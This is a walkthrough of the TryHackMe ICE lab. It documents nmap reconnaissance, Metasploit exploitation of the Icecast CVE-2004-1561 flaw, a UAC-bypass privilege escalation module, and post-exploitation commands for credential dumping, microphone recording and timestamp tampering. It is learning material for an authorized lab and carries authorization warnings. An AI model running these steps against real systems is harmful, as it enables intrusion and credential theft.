# TryHackMe — ICE | Windows Icecast Walkthrough

> **Cybersecurity lab notes | Windows enumeration, vulnerability assessment, exploitation, and privilege escalation**

## Overview

This repository documents the **TryHackMe ICE** room, a deliberately vulnerable Windows lab featuring the Icecast streaming media service. It follows a seven-task tutorial and provides reproducible notes, commands, questions, and spaces for screenshots.

**Scope:** TryHackMe's authorized lab environment only. The IP addresses and results below come from the tutorial, **not from an independently completed run**. Replace examples with results from your own deployed machine before claiming completion. Never upload your personal OpenVPN configuration, private keys, tokens, or sensitive credentials.

**Tools:** Kali Linux / TryHackMe AttackBox, OpenVPN, Nmap, Metasploit, Meterpreter.

## Task 1 — Connect to the TryHackMe VPN

1. Open [TryHackMe Access](https://tryhackme.com/access) and download your personal OpenVPN configuration.
2. Open a terminal in the directory where the configuration was downloaded.
3. Connect:

   ```bash
   sudo openvpn your-config-file.ovpn
   ```

4. Wait for **Initialization Sequence Completed**.
5. Refresh the TryHackMe access page. Verify the green connected indicator and the VPN IP address.
6. Keep the OpenVPN terminal running while using the lab.

**Screenshot to add:** `screenshots/01-vpn-connected.png` (hide identifying information).

## Task 2 — Reconnaissance

Deploy the ICE machine in the room. Allow approximately three minutes to start and copy **your current target IP**. The tutorial used `10.10.162.253`; this is an example and may change.

```bash
export TARGET_IP="<YOUR_ICE_MACHINE_IP>"
ping -c 4 "$TARGET_IP"
sudo nmap -sC -sV -Pn "$TARGET_IP"
```

- `-sC`: default NSE scripts
- `-sV`: service/version detection
- `-Pn`: skip host discovery and treat target as online (useful if ICMP is blocked)

### Reported scan findings (tutorial example)

| Port | Service / significance |
| --- | --- |
| 135/tcp | Microsoft RPC |
| 139/tcp | NetBIOS session service |
| 445/tcp | SMB / Microsoft-DS |
| 3389/tcp | Remote Desktop Protocol |
| 5357/tcp | Microsoft HTTPAPI HTTPD |
| 8000/tcp | Icecast streaming service |
| 49152, 49153, 49154, 49158, 49159, 49160/tcp | Additional Microsoft RPC ports |

The tutorial identified **Windows 7 Professional SP1**, build **7601**, hostname **DARK-PC**, workgroup **WORKGROUP**.

**Room answers from the tutorial:** RDP port: `3389`; port 8000 service: `Icecast`; hostname: `DARK-PC`.

**Screenshot:** `screenshots/02-nmap-results.png`.

## Task 3 — Gain Access (authorized ICE lab)

The tutorial identifies **Icecast 2.0.1 (Win32)** and **CVE-2004-1561**. It reports an **impact score of 6.4**; this figure is taken from the tutorial and should be checked against the relevant scoring source and version.

Start Metasploit:

```bash
msfconsole
search icecast
use exploit/windows/http/icecast_header
show options
```

Configure the target and your own VPN listener IP:

```bash
ip -4 addr show tun0
```

Within Metasploit:

```text
set RHOSTS <YOUR_ICE_MACHINE_IP>
set LHOST <YOUR_TUN0_IP>
show options
run
```

A successful attempt in the lab should open a Meterpreter session. **Do not use these steps against systems you do not own or have explicit permission to test.**

**Room answers:** Module: `exploit/windows/http/icecast_header`; commonly required blank option: `RHOSTS`.

**Screenshot:** `screenshots/03-meterpreter-session.png`.

## Task 4 — Privilege Escalation

In the tutorial's initial Meterpreter session:

```text
ps
sysinfo
```

The `ps` output reportedly shows `icecast2.exe` running as **Dark**. `sysinfo` reports Windows build **7601** and an x64 operating system. Note that the **Meterpreter process architecture** and **OS architecture** are not necessarily the same.

The tutorial identifies a local UAC bypass module:

```text
exploit/windows/local/bypassuac_eventvwr
```

To examine local escalation options in an authorized lab, background the Meterpreter session, note its ID, and inspect the module:

```text
background
sessions
use exploit/windows/local/bypassuac_eventvwr
show options
set SESSION 1
set LHOST <YOUR_TUN0_IP>
run
```

Replace `1` with the actual session ID. Compatibility and results depend on the Windows build, permissions, and module requirements. If a new session opens, inspect its context:

```text
getuid
getprivs
```

**Room answers:** Local module: `exploit/windows/local/bypassuac_eventvwr`; ownership-related privilege: `SeTakeOwnershipPrivilege`.

**Screenshot:** `screenshots/04-privilege-check.png`.

## Task 5 — Looting and Credential Security

The tutorial discusses Windows authentication, the LSASS process, and why elevated access can expose credentials. It names the Windows print spooler process **`spoolsv.exe`** and describes a SYSTEM-level session, verified with `getuid`.

It also introduces **Kiwi**, Metasploit's Mimikatz-related extension, and the `creds_all` command for inspecting credentials. These are sensitive post-exploitation capabilities: do not collect or publish real users' passwords or authentication material.

**Room answers from the tutorial:** Printer service: `spoolsv.exe`; elevated identity: `NT AUTHORITY\SYSTEM`; credential-related command: `creds_all`.

The tutorial also discloses a lab account password. It is deliberately **not reproduced in this public portfolio**.

**Screenshot:** `screenshots/05-system-context.png` (redact secrets).

## Task 6 — Post-Exploitation Concepts

The tutorial introduces the following Meterpreter and Windows security concepts:

| Command / concept | Purpose | Caution |
| --- | --- | --- |
| `hashdump` | Retrieve local password hashes | Credential material; do not publish |
| `screenshare` | Observe a remote desktop | Privacy-sensitive |
| `record_mic` | Capture microphone audio | Requires explicit authorization and consent |
| `timestomp` | Modify file timestamps | Can obstruct forensic analysis |
| Golden Ticket | Forged Kerberos ticket in a domain | Domain-specific persistence risk |
| RDP | Interactive remote desktop access | Can affect an active user session |

**Important:** A Golden Ticket requires a suitable Active Directory/Kerberos environment; it is not automatically applicable to a standalone Windows 7 workgroup machine. The tutorial also mentions the Metasploit `post/windows/manage/enable_rdp` module, which changes system configuration. Such actions should be restricted to explicitly permitted labs.

## Task 7 — Extra Credit

Explore the Icecast vulnerability's public advisory and corresponding Exploit-DB material to understand how a manual exploit differs from using Metasploit. Document the vulnerability's root cause, affected versions, prerequisites, and mitigations. Do not test third-party hosts.

## Screenshots and evidence

Add your own screenshots using these filenames:

| Filename | Evidence to capture |
| --- | --- |
| `screenshots/01-vpn-connected.png` | Connected TryHackMe VPN |
| `screenshots/02-nmap-results.png` | Actual Nmap results |
| `screenshots/03-meterpreter-session.png` | Authorized lab session |
| `screenshots/04-privilege-check.png` | Privilege verification |
| `screenshots/05-system-context.png` | Redacted SYSTEM context |

**Screenshot status:** Placeholders only; no screenshots have been uploaded yet.

## Lessons Learned

- VPN connectivity must be established before targeting a TryHackMe lab machine.
- Enumeration provides the service and OS context needed for vulnerability analysis.
- Exploit compatibility depends on the actual version and system architecture.
- Privilege escalation and post-exploitation activity require clear authorization.
- Good security documentation separates tutorial observations from personally verified results and protects sensitive data.

## References

- [TryHackMe](https://tryhackme.com/)
- [TryHackMe VPN Access](https://tryhackme.com/access)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Metasploit Documentation](https://docs.metasploit.com/)
- [CVE-2004-1561](https://www.cve.org/CVERecord?id=CVE-2004-1561)

---

**Portfolio note:** This write-up is based on a narrated tutorial. As I complete the room independently, I will replace example outputs with my own screenshots, observations, and verified findings.
